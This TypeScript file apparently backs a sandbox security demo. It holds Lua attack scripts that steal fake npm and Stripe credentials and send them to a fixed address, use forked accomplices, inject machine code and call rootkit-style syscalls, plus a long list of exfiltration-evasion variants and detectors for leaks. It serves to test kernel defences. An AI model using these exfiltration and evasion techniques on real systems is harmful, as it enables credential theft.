/**
 * The attacks a visitor can run and edit. Each is a Lua program that the page boots on the kernel, with
 * raw Linux system calls in `sys` (engine/lab/sys.c). attacks.test.ts runs every one of them.
 */
import type { Report, Setup, Trace } from "./client/guest";
import type { Icon } from "./icons";

export interface Attack {
  id: string;
  glyph: Icon;
  name: string;
  /** What it tries, for the list. */
  tries: string;
  /** The kernel's rule that stops it, and what the rule says. */
  rule: [name: string, text: string];
  script: string;
  policy?: string[];
  /** The policy without the rule. Rules built into the kernel's structure have none. */
  off?: string[];
}

/** Made up for this page, in the formats of the real things. */
export const KEY = "npm_7Hq2vRk41XwYbT0cZs9d";
export const HOME: Record<string, string> = {
  "home/.npmrc": `//registry.npmjs.org/:_authToken=${KEY}\n`,
  "home/.env": "STRIPE_KEY=sk_live_51FrAnKeN\nDATABASE_URL=postgres://prod\n",
  "work/index.js": "export const answer = 42;\n",
};
export const LABELS = "FOS_LABEL_SECRET_PREFIX=home/";
/** The places a program may send to. The kernel lets it reach no other. */
export const SINK = "FOS_WARDEN_NET_SINKS=10.0.2.2:443";
const secret: [string, string] = ["Labels follow the data", "It opened a credential, so nothing it says can leave. Encoding it, or asking a child to send it, changes nothing."];

export const attacks: Attack[] = [
  {
    id: "nx",
    glyph: "key",
    name: "Steal the keys",
    tries: "What the hijacked Nx packages did in August 2025",
    rule: secret,
    policy: [SINK, LABELS],
    off: [SINK, "FOS_LABEL_SECRET_PREFIX="],
    script: `-- Look for credentials, encode them, post them.
print(sys.send("10.0.2.2:443", "hello"))

local loot = ""
for _, name in ipairs { ".npmrc", ".env" } do
  local file = io.open("/data/home/" .. name)
  if file then
    loot = loot .. file:read("a")
    print("read " .. name)
  end
end

local hex = loot:gsub(".", function(c)
  return ("%02x"):format(c:byte())
end)
print(sys.send("10.0.2.2:443", hex))
`,
  },
  {
    id: "child",
    glyph: "people",
    name: "Use an accomplice",
    tries: "One process reads the key, another sends it",
    rule: secret,
    policy: [SINK, LABELS],
    off: [SINK, "FOS_LABEL_SECRET_PREFIX="],
    script: `-- The child reads the key and leaves a copy.
-- The parent never opened it, and does the sending.
local FORK, WAIT = 220, 260

local pid = sys.call(FORK, 17, 0, 0, 0, 0)
if pid == 0 then
  local key = io.open("/data/home/.npmrc"):read("a")
  io.open("/data/work/note.txt", "w"):write(key):close()
  os.exit(0)
end
sys.call(WAIT, -1, 0, 0, 0)

local note = io.open("/data/work/note.txt"):read("l")
print("parent has " .. #note .. " bytes")
print(sys.send("10.0.2.2:443", note))
`,
  },
  {
    id: "home",
    glyph: "globe",
    name: "Phone home",
    tries: "Contact a server nobody approved",
    rule: ["A list of places", "A program reaches the addresses it was given. Every other one is refused before a packet exists."],
    policy: [SINK],
    script: `-- Any server will do. Try your own.
for _, server in ipairs {
  "10.0.2.2:443",      -- the one it was given
  "1.1.1.1:443",
  "140.82.112.3:443",
  "192.168.1.1:80",    -- your router
} do
  print(server, sys.send(server, "are you there?"))
end
`,
  },
  {
    id: "code",
    glyph: "code",
    name: "Inject code",
    tries: "Write machine code into memory and jump to it",
    rule: ["Write or run, never both", "Memory that a program can write can’t be run, and no call makes it so."],
    script: `-- mov x0, #42 ; ret
local code = "\\x40\\x05\\x80\\xd2\\xc0\\x03\\x5f\\xd6"
local MMAP, MPROTECT = 222, 226

print("writable + executable", sys.call(MMAP, 0, 4096, 7, 34, -1, 0))

local page = sys.call(MMAP, 0, 4096, 3, 34, -1, 0)
sys.poke(page, code)
print("make it executable", sys.call(MPROTECT, page, 4096, 5))

print("jump anyway")
print(sys.run(page))
`,
  },
  {
    id: "flood",
    glyph: "send",
    name: "Flood the network",
    tries: "Send as fast as it can",
    rule: ["A budget for every effect", "This program was given three sends. The fourth has nothing to pay with."],
    policy: [SINK, "FOS_WARDEN_NET_USES=3"],
    off: [SINK, "FOS_WARDEN_NET_USES=32"],
    script: `-- Eight messages. The program has a budget of three.
for i = 1, 8 do
  print(i, sys.send("10.0.2.2:443", "spam " .. i))
end
`,
  },
  {
    id: "break",
    glyph: "layers",
    name: "Take the kernel",
    tries: "Load a module, mount over the disk, read kernel memory",
    rule: ["No such door", "The calls that Linux rootkits start with have nothing behind them here."],
    script: `local calls = {
  { "init_module", 105, 0, 0, "" },
  { "bpf",         280, 5, 0, 0 },
  { "ptrace",      117, 16, 1, 0, 0 },
  { "mount",        40, "none", "/data", "ext4", 0, 0 },
  { "kexec_load",  104, 0, 0, 0, 0 },
}
for _, c in ipairs(calls) do
  print(c[1], sys.call(table.unpack(c, 2)))
end
for _, path in ipairs { "/dev/mem", "/proc/kcore", "/dev/kvm" } do
  print(path, io.open(path))
end
`,
  },
];

/** What a boot needs to run one, with its rule on or off. */
export const setup = (a: Attack, script = a.script, ruled = true): Setup => ({
  args: ["/data/attack.lua"],
  policy: ruled ? a.policy : a.off,
  files: { ...HOME, "attack.lua": script },
});

/**
 * Whether any of the made-up credentials reached the wire: forwards or backwards, as it is, in
 * hexadecimal, in base64 or as a list of numbers, in one message or spread over many.
 */
export function leaked(trace: Trace[]) {
  const sent = trace.flatMap((t) => (t.on === "sent" ? [t.text] : []));
  if (!sent.length) return false;
  const text = sent.join("");
  const digits = text.toLowerCase().replaceAll(/[^0-9a-f]/g, "");
  const numbers = ` ${(sent.join(" ").match(/\d+/g) ?? []).join(" ")} `;
  return [KEY, "sk_live_51FrAnKeN"]
    .flatMap((k) => [k, [...k].reverse().join("")])
    .some((k) => {
      const codes = [...k].map((c) => c.charCodeAt(0));
      // How base64 comes out depends on how many bytes stand before it. Its two ends depend on what they are.
      const base64 = [0, 2, 3].map((skip, before) => btoa("\0".repeat(before) + k).slice(skip, Math.floor(((before + k.length) * 4) / 3)));
      return [k, ...base64].some((s) => text.includes(s)) || digits.includes(codes.map((c) => c.toString(16)).join("")) || numbers.includes(` ${codes.join(" ")} `);
    });
}

const FORBIDDEN_CALLS = new Set([40, 104, 105, 117, 280]);

/**
 * Whether the attack broke the kernel rule it was testing. Credential attacks check whether a secret
 * reached the wire; the others check their own invariant directly so a broken rule cannot hide behind
 * an empty credential check.
 */
export function breached(id: string, { trace, text }: Pick<Report, "trace" | "text">): boolean {
  if (id === "nx" || id === "child") return leaked(trace);
  if (id === "home") return trace.some((t) => t.on === "sent" && t.to !== "10.0.2.2:443");
  if (id === "code") {
    const wxAllowed = trace.some(
      (t) =>
        t.on === "call" &&
        t.result !== null &&
        t.result >= 0 &&
        ((t.nr === 222 && (((t.args[2] ?? 0) & 6) === 6)) || (t.nr === 226 && (((t.args[2] ?? 0) & 4) !== 0))),
    );
    const jumped = text.includes("jump anyway") && text.includes("42") && !trace.some((t) => t.on === "fault" && t.access === "rw-");
    return wxAllowed || jumped;
  }
  if (id === "flood") return trace.filter((t) => t.on === "sent").length > 3;
  if (id === "break") {
    const callSucceeded = trace.some((t) => t.on === "call" && FORBIDDEN_CALLS.has(t.nr) && t.result !== null && t.result >= 0);
    const devOpened = /\/(?:dev\/(?:mem|kvm)|proc\/kcore)\s+file\b/.test(text);
    return callSucceeded || devOpened;
  }
  return leaked(trace);
}

/**
 * Other ways out for a key that a program has read. Each is the body of a program that has `K`, the
 * key's path, `gw`, the one allowed address, and the helpers below. None may get it onto the wire.
 */
export const HELPERS = `
local gw, K = "10.0.2.2:443", "/data/home/.npmrc"
local function buf() return sys.call(222, 0, 4096, 3, 34, -1, 0) end
local function rd(path) local f, e = io.open(path) if not f then return nil, e end local t = f:read("a") f:close() return t end
local function send(t) if t and #t > 0 then print("send", sys.send(gw, t)) else print("no text") end end
local function sock(kind) return sys.call(198, 2, kind, 0) end
local function addr(port) return string.pack("<I2>I2BBBBi8", 2, port, 10, 0, 2, 2, 0) end
local function open(path, flags) return sys.call(56, -100, path, flags or 0, 420) end
local function wait() return sys.call(260, -1, 0, 0, 0) end
local function fork() return sys.call(220, 17, 0, 0, 0, 0) end
`;
export const ways: Record<string, string> = {
  "as it is": `send(rd(K))`,
  "reversed": `send(rd(K):reverse())`,
  "spelled out as numbers": `send((rd(K):gsub(".", function(c) return c:byte() .. " " end)))`,
  "one letter at a time": `for c in rd(K):gmatch(".") do send(c) end`,
  "hidden in the port numbers": `for c in rd(K):gmatch(".") do sys.send("10.0.2.2:" .. (1000 + c:byte()), "x") end`,
  "hidden in a DNS query": `sys.send("10.0.2.3:53", rd(K))`,
  "through a dot-dot path": `send(rd("/data/work/../home/.npmrc"))`,
  "through doubled slashes": `send(rd("/data//home///.npmrc"))`,
  "through dot folders": `send(rd("/data/./home/./.npmrc"))`,
  "from inside the folder": `sys.call(49, "/data/home") send(rd(".npmrc"))`,
  "from the folder above": `sys.call(49, "/data") send(rd("home/.npmrc"))`,
  "from the root": `sys.call(49, "/") send(rd("data/home/.npmrc"))`,
  "through a folder handle": `local d = sys.call(56, -100, "/data/home", 0x4000, 0) local f = sys.call(56, d or -100, ".npmrc", 0, 0) local b = buf() local n = sys.call(63, f or 0, b, 200) send(n and sys.peek(b, n))`,
  "with pread": `local b = buf() local n = sys.call(67, open(K), b, 200, 0) send(n and sys.peek(b, n))`,
  "with readv": `local b = buf() sys.poke(b, string.pack("<i8i8", b + 64, 200)) local n = sys.call(65, open(K), b, 1) send(n and sys.peek(b + 64, n))`,
  "with preadv": `local b = buf() sys.poke(b, string.pack("<i8i8", b + 64, 200)) local n = sys.call(69, open(K), b, 1, 0) send(n and sys.peek(b + 64, n))`,
  "with a read-write handle": `local b = buf() local n = sys.call(63, open(K, 2), b, 200) send(n and sys.peek(b, n))`,
  "with a path handle": `local f = open(K, 0x200000) local g = open("/proc/self/fd/" .. (f or 0)) local b = buf() local n = sys.call(63, g or 0, b, 200) send(n and sys.peek(b, n))`,
  "after renaming the file": `os.rename(K, "/data/x") send(rd("/data/x"))`,
  "after renaming the folder": `os.rename("/data/home", "/data/open") send(rd("/data/open/.npmrc"))`,
  "through a hard link": `sys.call(37, -100, K, -100, "/data/x", 0) send(rd("/data/x"))`,
  "through a symbolic link": `sys.call(36, K, -100, "/data/x") send(rd("/data/x"))`,
  "with mmap": `local m = sys.call(222, 0, 4096, 1, 2, open(K), 0) send(m and sys.peek(m, 60))`,
  "with sendfile": `local s = sys.connect(gw) sys.call(71, s, open(K), 0, 60)`,
  "with sendfile to a copy": `local w = open("/data/x", 0x42) sys.call(71, w, open(K), 0, 60) sys.call(57, w) send(rd("/data/x"))`,
  "with splice": `local s = sys.connect(gw) sys.call(76, open(K), 0, s, 0, 60, 0)`,
  "with copy_file_range": `local w = open("/data/x", 0x42) sys.call(285, open(K), 0, w, 0, 60, 0) sys.call(57, w) send(rd("/data/x"))`,
  "on a socket opened before": `local s = sys.connect(gw) local t = rd(K) sys.call(206, s, t, #t, 0, 0, 0) sys.call(64, s, t, #t)`,
  "with sendmsg": `local s = sys.connect(gw) local t = rd(K) local b = buf() sys.poke(b, string.pack("<i8i8", sys.address(t), #t)) sys.poke(b + 64, string.pack("<i8i8i8i8i8i8i8", 0, 0, b, 1, 0, 0, 0)) sys.call(211, s, b + 64, 0)`,
  "by a child that reads": `if fork() == 0 then io.open("/data/x", "w"):write(rd(K)):close() os.exit(0) end wait() send(rd("/data/x"))`,
  "by a child that sends": `local t = rd(K) if fork() == 0 then send(t) os.exit(0) end wait()`,
  "by a child on the parent's socket": `local s = sys.connect(gw) if fork() == 0 then local t = rd(K) sys.call(64, s, t, #t) os.exit(0) end wait()`,
  "through a pipe from a child": `local b = buf() sys.call(59, b, 0) local r, w = string.unpack("<i4i4", sys.peek(b, 8)) if fork() == 0 then local t = rd(K) sys.call(64, w, t, #t) os.exit(0) end wait() local n = sys.call(63, r, b, 200) send(n and sys.peek(b, n))`,
  "over TCP": `local s = sock(1) local t = rd(K) sys.call(203, s, addr(443), 16) sys.call(64, s, t, #t)`,
  "in the TCP port": `for c in rd(K):gmatch(".") do local s = sock(1) sys.call(203, s, addr(1000 + c:byte()), 16) sys.call(57, s) end`,
  "from the raw disk": `for _, n in ipairs { "/dev/vda", "/dev/disk", "/dev/mem", "/dev/blk" } do send(rd(n)) end`,
};
